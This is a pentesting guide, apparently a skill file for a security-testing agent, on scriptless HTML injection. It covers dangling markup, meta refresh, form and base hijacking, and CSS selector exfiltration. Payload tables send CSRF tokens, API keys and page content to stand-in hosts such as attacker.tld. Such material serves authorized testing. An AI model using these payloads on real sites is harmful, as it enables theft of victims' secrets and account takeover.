---
name: dangling_markup
description: Scriptless HTML injection — dangling markup, CSS injection and form/base hijacking to exfiltrate CSRF tokens, secrets and page content when CSP or filters stop JavaScript
---

# Dangling Markup and Scriptless Injection

When you can inject HTML but not run script (strict CSP, sanitizer that strips
event handlers, `<script>` filtered), the injection is still exploitable: an
unclosed attribute or tag swallows the page content after it and sends it to
your server. The usual targets are CSRF tokens, OAuth codes, API keys, emails
and one-time links rendered **below** your injection point.

## Attack surface

- Reflected or stored HTML injection where XSS is blocked: CSP `script-src 'self'`/nonce-based, DOMPurify with default config, HTML email templates, Markdown renderers allowing raw HTML.
- Pages that render secrets after the injection point: account settings (CSRF tokens, API keys), OAuth consent pages, password-reset pages, invoice pages, admin views.
- Emails: injected markup in a notification email that is opened by the victim (dangling `<img src=` leaks the rest of the email).

## Detection — probe and signal

| Probe | Signal |
|---|---|
| `<b>bz</b>` | rendered bold → HTML injection exists |
| `"><img src=x onerror=alert(1)>` blocked by CSP (console shows CSP violation) | XSS not possible → try scriptless |
| `<img src='https://<interactsh>/?` (no closing quote) | callback whose query string contains the HTML that followed the injection (tokens, emails) |
| `<meta http-equiv="refresh" content='0;url=https://attacker.tld/?` | browser navigates, leaking following content (CSP does not govern navigation: `navigate-to` was never shipped, so meta refresh works under any `script-src`) |
| `<form action=https://attacker.tld/>` injected **before** an existing form's fields (or `<button form=x formaction=...>`) | victim's submit (with auto-filled passwords / CSRF tokens) goes to you |
| `<base href="https://attacker.tld/">` | relative scripts/forms/links load from you → script execution via relative `<script src>` even under `'self'`-less CSP misconfig, or form hijack |
| `<textarea>` / `<plaintext>` / `<!--` opened and never closed | page content captured inside an element you submit via an injected form |
| `<style>@import url(//attacker.tld/x.css)</style>` or `<link rel=stylesheet>` | CSS loads → CSS injection: attribute-selector exfiltration of token values character by character (`input[name=csrf][value^="a"]{background:url(//attacker/a)}`) |
| `<iframe name='` (dangling `name`) | the following content becomes `window.name` of the frame; navigate it to your origin and read `window.name` |

Browser constraints:
- Chrome blocks dangling `<img src>` URLs containing both a raw newline and `<` (dangling-markup mitigation). Use attributes whose captured content has no newline, `<a href>` + click, `<meta refresh>`, `<form>`, `<base target>`/`window.name` tricks, or exfil via CSS instead.
- `<base target='` dangling: sets the link target to the remaining page text; any link the victim clicks opens a window named with that text — readable from your page via `window.name`.

## Exfiltration recipes

| Goal | Payload (inject before the secret) |
|---|---|
| Leak token in an `<input value>` below | `<img src='https://ATT/?` |
| Leak via navigation (Chrome-safe) | `<meta http-equiv=refresh content='0; url=https://ATT/?` |
| Hijack existing form | `<form action=https://ATT/ method=post>` placed before the real form's inputs |
| CSS char-by-char (token in attribute) | generate rules `input[value^="<known><c>"]{background:url(https://ATT/?p=<known><c>)}` for each `c`; iterate via `@import` chaining (sequential import trick) |
| window.name | `<a href=https://ATT/read target='` + victim click, or `<iframe src=https://ATT/ name='` |

Reference: `search_payload_reference(query="dangling markup", topic="xss")` and
`search_payload_reference(query="css injection exfiltrate", topic="css_injection")`.

## Proof standard

- Show XSS is blocked (CSP header or sanitizer behaviour), then the injected payload and your listener receiving **the victim account's secret** (CSRF token, API key) when the victim (your second account) loads the page.
- Then use the leaked value (CSRF token → state change on the victim; API key → authenticated call) to show impact.

## Anti-patterns

- Reporting HTML injection that only changes formatting.
- Payloads verified only in a browser that lacks Chrome's mitigation — state the browser and version you proved it in.
- Leaking content of your own session only; the victim must be a separate account.
